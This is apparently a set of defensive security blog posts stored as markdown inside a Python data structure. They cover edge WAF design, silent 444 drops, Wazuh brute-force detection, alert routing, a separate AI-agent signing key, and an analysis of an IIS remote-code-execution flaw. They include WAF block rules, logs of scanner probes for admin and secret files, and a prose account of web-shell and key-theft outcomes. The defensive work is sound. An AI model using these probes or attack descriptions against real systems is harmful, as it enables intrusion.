Notice what is **absent**: `web-app` cannot connect to `6443` (Kubernetes API), cannot reach `wazuh-indexer`, cannot probe `169.254.169.254` metadata endpoints, and cannot talk to other application namespaces.

---

## 5. Why This Changes Vulnerability Management Forever

When authentication is your only defense, every `CRITICAL` or `HIGH` CVE alert from `Trivy` triggers immediate anxiety because you must assume the vulnerable code path is reachable from the internet.

With **Global Edge Cross-Section + Network Control** in place, vulnerability triage becomes **reachability-driven** instead of panic-driven:

| Triage Tier | Condition | Action & SLA | Why It Is Safe |
| :--- | :--- | :--- | :--- |
| **P0 — Immediate (24h)** | Fixable `CRITICAL` on a **public-edge-reachable** component (CDN/WAF/public SSR) | Rebuild & roll out immediately | External attackers can actually reach this code path |
| **P1 — Scheduled (Weekly)** | Fixable `HIGH` or `CRITICAL` on **mesh-only / internal** services (`Keycloak` admin, internal dashboards) | Bundle into weekly release window | Protected by mesh ACLs + edge `403` isolation; zero internet exposure |
| **P2 — Observe Only** | Unfixable upstream CVEs (`fixedVersion` empty) or non-reachable library paths | Track in `VulnerabilityReport`; verify eBPF egress blocks exploitation | No lateral movement or external trigger path exists |

### 5.1 Real Edge Blocking Evidence (`ModSecurity phase:1`)
When automated scanners probe administrative or write APIs through the public CDN edge, `edge-gw-01` rejects them in `phase:1` before any packet crosses the WireGuard mesh:

```log
2026/12/11 04:06:46 [error] 602#602: *4495 [client 2001:db8:1420::d630] ModSecurity: Access denied with code 403 (phase 1). Matched "Operator `Rx' with parameter `^/threat/(?:admin|api/(?:auth|config|pipeline))(?:/|$)' against variable `REQUEST_URI' (Value: `/threat/api/auth/verify' ) [id "900102"] [msg "Blocked public access to Threat Harvester admin/internal API"] [hostname "origin.example.com"] [uri "/threat/api/auth/verify"]
2026/12/11 03:42:46 [error] 601#601: *4204 [client 198.51.100.24] ModSecurity: Access denied with code 403 (phase 1). Matched "Operator `Within' with parameter `GET HEAD OPTIONS' against variable `REQUEST_METHOD' (Value: `POST' ) [id "900103"] [msg "Blocked non-read HTTP method on Threat Harvester public path"] [hostname "origin.example.com"] [uri "/threat/api/incidents"]
```

---

## 6. Key Architectural Takeaways

1. **Authentication is not a perimeter**: An OIDC login page protects *authorized state*, not pre-authentication parsers, admin route handlers, or framework CVEs.
2. **Design a narrow Global Cross-Section**: Terminate TLS and cache at the CDN edge, verify origin-secret headers, and drop administrative/internal paths at the edge router before application code ever executes.
3. **Enforce L3/L4 Network Control everywhere**: Combine overlay mesh ACLs (`Headscale`/`WireGuard`) with eBPF `CiliumNetworkPolicy` so a compromised workload cannot pivot laterally.
4. **Reclaim operational sanity**: Once external reachability and blast radius are structurally constrained, CVE management shifts from reactive firefighting to disciplined, risk-weighted engineering.
"""
    },
    "silent-tcp-drop-444-vs-domain-waf-403-edge-defense": {
        "title": "Silent 444 Drops vs. Domain WAF 403 at the Edge",
        "excerpt": "Host IP bans break CDNs and lock out VPN operators. Drop raw IP scanners silently with HTTP 444 while blocking domain attacks with ModSecurity CRS 403.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["security", "infrastructure"],
            "tag": ["waf", "security", "kubernetes"]
        },
        "markdown": """## 1. Why Classical Host-Based IP Bans Fail in Modern Topologies

Traditional host-based Intrusion Prevention Systems (IPS) rely on scripts like `firewall-drop` to insert `iptables` or `nftables` `DROP` rules whenever an authentication failure or suspicious HTTP pattern appears in a log file.

In a modern layered infrastructure—combining a CDN edge (`CloudFront`), a WireGuard overlay mesh, and Kubernetes ingress—blind IP-level blocking creates three recurring operational failures:

1. **CDN Collateral Outages**: When all public traffic arrives from CDN edge PoPs (even with `X-Forwarded-For`), a misconfigured log parser that bans the peer IP cuts off thousands of legitimate users.
2. **Operator Self-DoS**: A few failed probes or expired tokens over a shared VPN gateway IP can lock administrators out of their own jump hosts.
3. **Unmanageable Allowlists**: Maintaining ever-changing CDN CIDR lists inside host firewall rules adds operational fragility and contradicts zero-trust design.

---

## 2. Separating "Detect" from "Enforce" Across Layers

![Silent TCP Drop 444 vs Domain WAF 403 Edge Defense Architecture](/_emdash/api/media/file/diag-silent-tcp-drop-444-vs-domain-waf-403-edge-defense.png)

Instead of letting a SIEM agent mutate host firewalls, we assign **detection** and **enforcement** to the exact layer that has full context:

| Traffic Type | Detection / Enforcement Layer | Action Taken | SIEM Noise Profile |
| :--- | :--- | :--- | :--- |
| **Direct-IP / Bad `Host` Scanners** | Edge Gateway `Nginx` | `return 444` (immediate TCP close, zero bytes returned) | Logged quietly at low severity (Info); **no alert notification** |
| **Missing Origin-Verify Secret** | Edge Gateway `Nginx` | `return 444` (drops CDN-bypass attempts) | Low-noise metric/counter |
| **Domain-Targeted Payloads** (`SQLi`, `XSS`, `RCE`, `/.env`) | `ModSecurity v3` + `OWASP CRS v4` | `HTTP 403 Forbidden` per request | High-signal security event forwarded to `Wazuh` SIEM |
| **East-West / Pod Pivot Attempts** | `Cilium` eBPF `CiliumNetworkPolicy` | Kernel-level L3/L4 packet drop | Audited via `Hubble` drops |

> **Design Principle**: `Wazuh` acts strictly as the **Detect & Correlate** engine (`Active Response` disabled cluster-wide). Enforcement happens inline at the proxy or eBPF datapath, never by mutating host `iptables`.

---

## 3. Implementing Silent `444` vs. Request-Level `403`

### 3.1 Edge `Nginx` Server Block (Dropping Non-CDN & Raw-IP Probes)
Automated internet scanners constantly sweep public IPv4 ranges for `/wp-login.php`, `/.git/config`, or `/boaform/admin/formLogin` using raw IP addresses. Returning `403 Forbidden` to those scanners wastes CPU, leaks server headers, and triggers noisy `HTTP 403` SIEM rules.

Nginx's non-standard `444` status code closes the TCP connection immediately without sending headers or a body:

```nginx
# Validate CDN origin-verify header via map
map $http_x_edge_secret $origin_allowed {
    default 0;
    "rotated-edge-secret-token" 1;
}

server {
    listen 80 default_server;
    listen 443 ssl http2 default_server;

    # 1. Drop raw IP scans and unknown Host headers silently
    if ($host != "origin.example.com") {
        return 444;
    }

    # 2. Drop requests bypassing the CDN edge
    if ($origin_allowed = 0) {
        return 444;
    }

    # 3. Domain-validated requests proceed to ModSecurity CRS v4
    modsecurity on;
    location / {
        proxy_pass http://k3s_ingress;
    }
}
```

### 3.2 Why `403` Is Reserved for Domain-Targeted Attacks
Once a request passes both the `Host` check and the `X-Edge-Secret` check, we know it genuinely traversed the CDN targeting our public domain. At that point:
- **ModSecurity v3 + OWASP CRS v4** inspects headers, query strings, and bodies, returning **`HTTP 403`** *only* for the offending request—never banning the CDN IP.
- **Wazuh SIEM** ingests those `403` events as high-confidence alerts, knowing 100% of background raw-IP scanner noise has already been discarded at `444`.

### 3.3 Real Edge Logs: `444` Noise Drops vs. `403` WAF Enforcement
```log
# /var/log/nginx/access.log — Raw IP / legacy router probes silently dropped (HTTP 444, 0 bytes)
198.51.100.74 - - [11/Dec/2026:06:56:10 +0000] "GET /boaform/adminformLogout//boaform/admin/login.asp HTTP/1.0" 444 0 "-" "Mozilla/5.0" "-" proto="HTTP/1.0" tls="-" host="203.0.113.10"
198.51.100.19 - - [11/Dec/2026:06:51:40 +0000] "GET / HTTP/1.1" 444 0 "-" "Mozilla/5.0 Chrome/123.0.0.0" "-" proto="HTTP/1.1" tls="TLSv1.3" host="203.0.113.10"

# /var/log/nginx/error.log — Domain-validated request blocked by ModSecurity (HTTP 403)
2026/12/11 04:06:46 [error] 602#602: *4495 [client 2001:db8:1420::d630] ModSecurity: Access denied with code 403 (phase 1). [id "900102"] [hostname "origin.example.com"] [uri "/threat/api/auth/verify"]
```

---

## 4. Operational Results

1. **Zero CDN Lockouts**: Edge PoP IPs are never blacklisted at the OS firewall level, even during sustained application-layer fuzzing.
2. **Dramatic Alert Noise Reduction**: Raw-IP port/path probes vanish from critical SIEM dashboards while remaining searchable in archive logs.
3. **Clear Incident Signal**: Every `403` alert in the security hub represents a real domain-targeted payload that actually reached the WAF rule engine.
"""
    },
    "wazuh-siem-cloud-gateway-ssh-bruteforce-detection": {
        "title": "Catching an Edge SSH Brute-Force via Homelab SIEM",
        "excerpt": "Cloud firewall misconfigurations expose port 22. See how our Kubernetes-hosted Wazuh SIEM caught a Level 10 SSH brute-force attack in real time.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["security"],
            "tag": ["security", "kubernetes"]
        },
        "markdown": """## 1. The Alert That Shouldn't Have Existed

While reviewing daily telemetry in our Kubernetes-hosted **Wazuh SIEM**, a cluster of **Rule Level 10** alerts suddenly fired:

> `sshd: brute force trying to get access to the system. Non existent user.`

The target host was our cloud edge gateway (`edge-gw-01`), which was supposed to have TCP port 22 closed to the public internet and accessible only over our WireGuard overlay mesh (`100.64.0.0/10`).

---

## 2. How the SIEM Caught What Cloud Firewall Reviews Missed

![Wazuh SIEM Detecting SSH Brute-Force on Cloud Edge Gateway](/_emdash/api/media/file/diag-wazuh-siem-cloud-gateway-ssh-bruteforce-detection.png)

1. **Continuous Agent Telemetry**: The `wazuh-agent` running on the cloud gateway streamed `/var/log/auth.log` events over the encrypted WireGuard tunnel directly to `wazuh-manager` inside the home k3s cluster.
2. **Correlation Rule Trigger**: Within seconds of an automated botnet sweeping `203.0.113.0/24`, Wazuh correlated repeated invalid-user `sshd` failures (`admin`, `ubuntu`, `oracle`, `postgres`) into a Level 10 brute-force alert:

```json
{
  "rule": {
    "id": "5712",
    "level": 10,
    "description": "sshd: brute force trying to get access to the system.",
    "groups": ["syslog", "sshd", "authentication_failures"],
    "mitre": { "id": ["T1110"], "tactic": ["Credential Access"], "technique": ["Brute Force"] },
    "firedtimes": 8
  },
  "agent": { "id": "001", "name": "edge-gw-01", "ip": "100.64.0.10" },
  "full_log": "Sep 28 15:30:00 edge-gw-01 sshd[1234]: Failed password for invalid user admin from 203.0.113.195 port 45222 ssh2",
  "data": { "srcip": "203.0.113.195", "srcport": "45222", "dstuser": "admin" },
  "location": "/var/log/auth.log"
}
```

3. **Root Cause Found Immediately**: Checking the cloud provider's instance firewall showed that a temporary maintenance rule allowing `0.0.0.0/0:22` had been left open. Because key-only authentication (`PasswordAuthentication no`) was enforced, no login succeeded—but without SIEM visibility, the exposed port would have remained unnoticed for months.

---

## 3. Permanent Remediation

- **Restrict SSH to Overlay CIDR Only**: Remove `0.0.0.0/0:22` in both the cloud packet filter and host `ufw`/`nftables`, allowing SSH strictly from `100.64.0.0/10`.
- **Keep Defense-in-Depth**: Never rely on a single cloud firewall checkbox—pair `PasswordAuthentication no` with centralized `Wazuh` log correlation so any accidental exposure is detected within minutes.
"""
    },
    "homelab-miniature-soc-alert-nexus-auto-remediation": {
        "title": "Miniature SOC: Alert Nexus & Auto-Remediation",
        "excerpt": "Raw alert JSON floods kill incident response. Learn how Alert Nexus normalizes SIEM/Prometheus events into Notion with circuit-broken recovery.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["security", "development"],
            "tag": ["security", "kubernetes", "notion"]
        },
        "markdown": """## 1. Beyond Passive Dashboards: Why a Homelab Needs an Alert Hub

Running Prometheus `Alertmanager`, `Wazuh` SIEM, and a `CTI` feed side-by-side quickly creates **fragmented alert fatigue**:
- `Alertmanager` fires infrastructure alerts (`LonghornVolumeDegraded`, `KubeMemoryOvercommit`).
- `Wazuh` fires security events (`ModSecurity 403`, `sshd` probes, audit anomalies).
- Auto-remediation controllers attempt restarts or PVC cleanups when workloads wedge.

Without a central router, every subsystem spams chat webhooks independently with no deduplication, no audit trail, and no circuit breaker.

---

## 2. Alert Nexus & Guarded Auto-Remediation Architecture

![Miniature SOC Architecture: Alert Nexus, Notion Hub & Auto-Remediation](/_emdash/api/media/file/diag-homelab-miniature-soc-alert-nexus-auto-remediation.png)

`Alert Nexus` acts as a unified FastAPI gateway sitting between telemetry sources and human/knowledge sinks:

1. **Normalized Ingestion**: Receives webhooks from `Alertmanager`, `Wazuh`, and `Auto-Remediation` workers, deduplicating noisy bursts.
2. **Structured Incident Ledger (`Notion`)**: Every significant firing alert or remediation action (`Restarted Keycloak StatefulSet`, `Deleted Stuck CNPG Replica PVC`, `Starting Volume FSCK Repair`) is recorded as a searchable item in a Notion Incident Hub database.
3. **Circuit-Broken Auto-Remediation**: Automated recovery scripts are bounded by retry limits; if a pod or volume fails repeatedly within a window, the **Circuit Breaker trips** (`[FIRING: CRITICAL] [Auto-Remediation] Circuit Breaker Tripped`), halting automated restarts and escalating to a human operator.

---

## 3. Real Production Notifications (Normalized Across 3 Sources)

Rather than describing abstract schemas, here are actual (anonymized) notifications produced by **Alert Nexus** in production—spanning Discord embeds, Notion Incident Hub payloads, Wazuh SIEM, and Prometheus Alertmanager.

### 3.1 Auto-Remediation Circuit Breaker Tripped (Discord Embed + Notion Payload)
When `keycloak/keycloak` hit `503` twice within 3,600 seconds, the auto-remediator tripped its circuit breaker and Alert Nexus dispatched an `@here` critical Discord embed alongside a Notion Incident Hub ticket:

```text
@here
[Alert Nexus (AutoRemediator)]
Title:   [FIRING: CRITICAL] [Auto-Remediation] Circuit Breaker Tripped: keycloak/keycloak
Status:  `FIRING`   | Severity: `CRITICAL`   | Target: `keycloak`
Ticket:  [Open Notion Ticket]
Footer:  Alert Nexus • Source: AutoRemediator
```

```json
{
  "type": "keycloak_503_stuck",
  "namespace": "keycloak",
  "target": "keycloak",
  "attempts": 2,
  "reason": "Max attempts (2) reached within 3600s"
}
```

### 3.2 Routine Auto-Remediation Action (Stuck CNPG Replica PVC Cleanup)
Non-critical self-healing actions are still logged to Notion with `WARNING` severity for auditability:

- **Ticket Title**: `[FIRING: WARNING] [Auto-Remediation] Deleted Stuck CNPG Replica PVC: keycloak/pg-keycloak-7`
```json
{
  "namespace": "keycloak",
  "cluster": "pg-keycloak",
  "pvc": "pg-keycloak-7",
  "age_seconds": 642
}
```

### 3.3 Wazuh SIEM + ModSecurity CRS Alert (MITRE ATT&CK `T1083`)
When an external scanner (`198.51.100.42`) triggered OWASP CRS rule `949110` on our edge gateway (`edge-gw-02`), Alert Nexus grouped the alert by `Rule ID + Agent + Source IP` and enriched it with MITRE ATT&CK metadata:

- **Ticket Title**: `[WAZUH: WARNING] [edge-gw-02] ModSecurity rejected a query`
```json
{
  "rule": {
    "id": "31333",
    "level": 7,
    "description": "ModSecurity rejected a query",
    "groups": ["nginx", "web", "modsecurity"],
    "mitre": {
      "id": ["T1083"],
      "tactic": ["Discovery"],
      "technique": ["File and Directory Discovery"]
    }
  },
  "agent": { "id": "015", "name": "edge-gw-02", "ip": "100.64.0.14" },
  "full_log": "ModSecurity: Access denied with code 403 (phase 2). Matched TX:BLOCKING_INBOUND_ANOMALY_SCORE (Value: 5) [id \"949110\"] [ver \"OWASP_CRS/4.25.2\"] [hostname \"gw.example.com\"] [uri \"/\"]",
  "data": { "srcip": "198.51.100.42" }
}
```

### 3.4 Prometheus Alertmanager Storage Alert (`LonghornVolumeDegraded`)
```json
{
  "labels": {
    "alertname": "LonghornVolumeDegraded",
    "namespace": "longhorn-system",
    "node": "worker-02",
    "pod": "longhorn-manager-8whbf",
    "pvc": "opencloud-pvc",
    "pvc_namespace": "opencloud",
    "severity": "warning",
    "volume": "pvc-a1b2c3d4-0000-4000-8000-000000000001"
  },
  "annotations": {
    "summary": "Longhorn volume degraded",
    "description": "Longhorn volume (PVC: opencloud-pvc) in namespace opencloud is degraded for more than 10 minutes."
  }
}
```

---

## 4. Why Circuit Breakers & Deduplication Matter in Self-Healing Systems

Self-healing automation without a circuit breaker turns a minor transient error into a **destructive restart storm** (e.g., repeatedly deleting and recreating a replica PVC while a storage node is offline). By pairing `Alert Nexus` `Fingerprint`-based deduplication (`Status != Resolved` check before creating new Notion tickets, plus automatic `Resolved` transition on clear webhooks) with a hard trip threshold, the cluster handles routine single-fault hiccups automatically while escalating systemic faults cleanly.
"""
    },
    "separating-human-1password-and-ai-container-git-signing-keys": {
        "title": "Human 1Password vs. Scoped AI Container Git Keys",
        "excerpt": "Forwarding desktop 1Password SSH agents into automation stalls on lock. Separate hardware-backed human signing from scoped container agent SSH keys.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["security", "development"],
            "tag": ["security", "tools"]
        },
        "markdown": """## 1. The Friction: Desktop-Bound SSH Agents vs. Automated Releases

Using `1Password` (or hardware-backed SSH agents) for `git commit -S` and `git push` is great for human operators—every signature requires interactive desktop approval.

However, when an AI coding agent or devcontainer workflow tries to push a verified release tag or merge a PR while the workstation is locked or unattended, forwarded agent sockets fail with:

```text
sign_and_send_pubkey: signing failed for ED25519 from agent: communication with agent failed
```

Disabling commit signing (`commit.gpgsign = false`) is the wrong answer—it erases cryptographic provenance. Sharing the human's personal key file unencrypted is equally undesirable.

---

## 2. Two-Identity Architecture: Host Human Key vs. Container AI Key

![Separating Human 1Password Signing and Scoped Container AI Signing Keys](/_emdash/api/media/file/diag-separating-human-1password-and-ai-container-git-signing-keys.png)

The clean solution is **identity separation** between the host and the workspace container:

| Environment | SSH Auth & Signing Key | Control & Audit Trail | Best Used For |
| :--- | :--- | :--- | :--- |
| **Host Machine (Human)** | `1Password` SSH agent (`agent.sock`) | Interactive desktop/biometric approval per sign/push | Human-authored commits, final manual reviews |
| **Workspace Container (AI)** | Dedicated `~/.ssh/id_ed25519_ai_agent` (`IdentityAgent none`) | Isolated in container volume, registered in `allowed_signers` + GitHub | Automated `develop` pushes, PR merges, release tagging |

### 2.1 Container Isolation Configuration
Inside the workspace container, `GIT_CONFIG_GLOBAL` points to a dedicated `gitconfig` with `commit.gpgsign = true` and `tag.gpgsign = true` using the container's own SSH signing key, while `~/.ssh/config` sets `IdentityAgent none` so it never blocks on the host's forwarded socket:

```ini
# Container ~/.ssh/config
Host github.com
    HostName github.com
    User git
    IdentityFile ~/.ssh/id_ed25519_ai_agent
    IdentitiesOnly yes
    IdentityAgent none
```

And in `allowed_signers`, both the human key and the AI agent key are explicitly listed so `git log --show-signature` verifies and distinguishes every commit:

```text
$ git log -1 --oneline --show-signature
9871b43 Good "git" signature for bot@example.com with ED25519 key SHA256:<REDACTED_KEY_FINGERPRINT>
docs(skills): record Cilium Gateway API + Tailscale datapath invariants
```

---

## 3. Key Takeaways

1. **Never weaken signing policy for automation**: Keep `commit.gpgsign = true` and `tag.gpgsign = true` enforced everywhere.
2. **Give AI agents a distinct, revocable SSH identity**: If a container key ever needs rotation, you revoke one dedicated key without touching human credentials.
3. **Preserve branch protection**: Even with an authenticated container key, enforce PR-only promotion (`develop -> main` via `--merge`) so automation can never bypass CI gates.
"""
    },
    "nemesiis-cve-2026-142748-internal-iis-lateral-movement": {
        "title": "NemesIIS: Why Internal IIS Is the Real Threat",
        "excerpt": "NemesIIS (CVE-2026-142748) hits classic ASP.NET on IIS. Direct exploits hit neglected hosts, while lateral movement to internal IIS is the real threat.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["security", "infrastructure"],
            "tag": ["security", "waf", "architecture"]
        },
        "markdown": """## 1. Overview: NemesIIS (CVE-2026-142748) in Context

**NemesIIS** (**CVE-2026-142748**, CVSS **9.8**) is a critical pre-authentication remote code execution (RCE) vulnerability in **classic ASP.NET** running on Microsoft .NET Framework (`3.5`, `4.6.2`–`4.7.2`, `4.8`, `4.8.1`) under **Internet Information Services (IIS)** across Windows Server `2016` through `2025` (as well as Windows 10/11). Modern **ASP.NET Core / .NET 5+** workloads are **not affected**.

Technically, it is a logic-based code-injection flaw in the ASP.NET runtime compilation path: a single crafted HTTP request containing specific characters in the URL path can trick the runtime into compiling and executing arbitrary code on the server, enabling attackers to drop web shells or exfiltrate `machineKey` secrets.

Whenever a critical IIS RCE appears, headlines naturally focus on internet-facing IIS servers getting popped with a single HTTP request. Yet from an infrastructure architecture perspective, that framing misses two more important questions:

1. **Why would anyone expose IIS directly to the public internet in the first place?**
2. **If well-maintained environments rarely expose IIS directly, where does the real operational danger lie?**

---

## 2. Why Put IIS on a Global IP? (Engineering Reality vs. Legacy Debt)

From a pure engineering standpoint, putting IIS directly on a public IP makes almost no sense today:

- **Modern .NET Runs on Linux**: Cross-platform .NET runs natively on Linux containers behind standard reverse proxies (`Nginx`, `Envoy`, `Caddy`). Paying Windows Server licensing fees just to terminate public HTTP traffic on IIS is rarely justifiable for greenfield web services.
- **Reverse Proxy + WAF Is Baseline**: Even when a legacy `.NET Framework` application genuinely requires Windows/IIS, the standard topology places a hardened Linux reverse proxy and WAF at the edge—never IIS listening directly on `0.0.0.0/0` ports `80/443`.

So why do internet-exposed IIS instances still show up in external attack-surface scans? Almost always due to **human and legacy organizational factors**, not technical merit:

| Factor | How It Leaves IIS Exposed |
| :--- | :--- |
| **Windows Integrated Auth (NTLM/Kerberos)** | Legacy intranet apps rely on NTLM/Kerberos pass-through semantics that break or behave inconsistently behind L7 reverse proxies, leading teams to expose IIS directly. |
| **Organizational Inertia** | Teams unfamiliar with Linux operations default to Windows GUI administration and vendor-supported stacks for perceived accountability. |
| **Operational Misconfiguration** | Firewall rules, NAT port forwards, or cloud security groups are left open to `0.0.0.0/0` by mistake—or an emergency troubleshooting rule is never reverted. |

In short, a properly engineered environment does not intentionally place raw IIS on the public internet unless an operational mistake occurs.

---

## 3. Direct Internet Exploitation Hits Neglected Hosts

When active exploitation of NemesIIS occurs from the public internet, the victims are overwhelmingly **abandoned or End-of-Support (EOS) environments**—legacy Windows Server instances (such as long-expired `2012 R2` fossils) left unpatched, unmonitored, and unprotected by any upstream WAF.

In contrast, a reasonably maintained stack rarely falls to opportunistic internet scanning alone:

- **Current, patched Windows Server**: Microsoft issued security updates for supported releases (`2016`–`2025`).
- **Upstream WAF / Reverse Proxy**: Path-normalization and inspection rules at the edge catch malformed request paths before they reach the backend.
- **Private / Zero-Trust Access**: Internal web apps are placed behind VPN or Zero-Trust mesh ACLs rather than public DNS.

> **Key Observation**: Direct internet "one-shot" RCE is primarily a symptom of **patch abandonment or accidental exposure**, not an unavoidable fate of modern architectures.

---

## 4. The Real Threat: Lateral Movement to Internal IIS

The far more dangerous scenario is **not** a public IIS server—it is **an internal IIS server sitting behind a hardened perimeter**.

![NemesIIS Lateral Movement Behind the Perimeter](/_emdash/api/media/file/diag-nemesiis-cve-2026-142748-internal-iis-lateral-movement.png)

```text
Scenario A: Two-Stage Pivot via Edge Proxy
  [Attacker] ──(separate flaw)──▶ [Linux Reverse Proxy] ──(trusted internal HTTP)──▶ [Backend IIS (NemesIIS)]

Scenario B: Malware Lateral-Movement Module
  [Infected Workstation] ──(internal LAN scan)──▶ [Intranet IIS (2016-2025, unpatched)] ──▶ [AD Compromise]
```

### 4.1 Two-Stage Pivot Behind a Linux Frontend
Even if your public edge is a hardened Linux reverse proxy, compromising that frontend (or any DMZ workload) via an unrelated vulnerability gives the attacker **direct reachability along legitimate internal HTTP routes** to the backend IIS instance. Edge WAF rules are bypassed once traffic originates from inside the trusted proxy tier.

### 4.2 Latest Windows Server Versions Are Still Vulnerable
Unlike legacy-only bugs, NemesIIS affects **Windows Server 2022 and 2025** whenever classic ASP.NET on .NET Framework is enabled. Because internal IIS servers are "not exposed to the internet," teams routinely defer their patch windows—leaving high-value, domain-joined servers wide open inside the LAN.

### 4.3 Malware Lateral-Movement Modules
The worst-case scenario does not even start at IIS:

1. An employee endpoint is compromised via phishing or an unpatched client tool.
2. Post-exploitation tooling or a wormable malware module scans internal `10.0.0.0/8` or `192.168.0.0/16` subnets for HTTP/HTTPS services.
3. Upon detecting IIS with classic ASP.NET, the module fires the **NemesIIS** single-request exploit over ordinary internal LAN traffic.
4. Because internal IIS hosts often run domain-joined with broad Active Directory (`AD`) trust or over-privileged service accounts, a single internal RCE can escalate into **domain-wide compromise in minutes**.

---

## 5. Defensive Takeaways

Securing against NemesIIS—and similar framework-level RCEs—requires treating **internal reachability** with the same rigor as public exposure:

1. **Never Expose Raw IIS to `0.0.0.0/0`**: Keep IIS behind an upstream WAF/reverse proxy or restrict access to authenticated VPN / Zero-Trust mesh paths. Audit cloud security groups and NAT rules regularly for accidental exposure.
2. **Apply Internet-Facing Patch SLAs to Internal IIS**: Do not deprioritize patches for intranet ASP.NET servers. If an internal host runs Windows Server `2016`–`2025` with classic ASP.NET enabled, patch it on the same emergency cadence as public nodes.
3. **Micro-Segment East-West HTTP Traffic**: Restrict which subnets and hosts can reach internal IIS ports (`80`/`443`). Employee workstations should not have unrestricted L4 access to backend application tiers that are meant to be reached only via a reverse proxy.
4. **Minimize AD Blast Radius**: Isolate IIS application pools and service accounts using least-privilege principles and AD tiering so an IIS compromise cannot trivially pivot into Domain Admin credentials.

---

> *"Surely you aren't still running a fossil like Windows Server 2012 R2 in production... right?"*
"""
    }
}


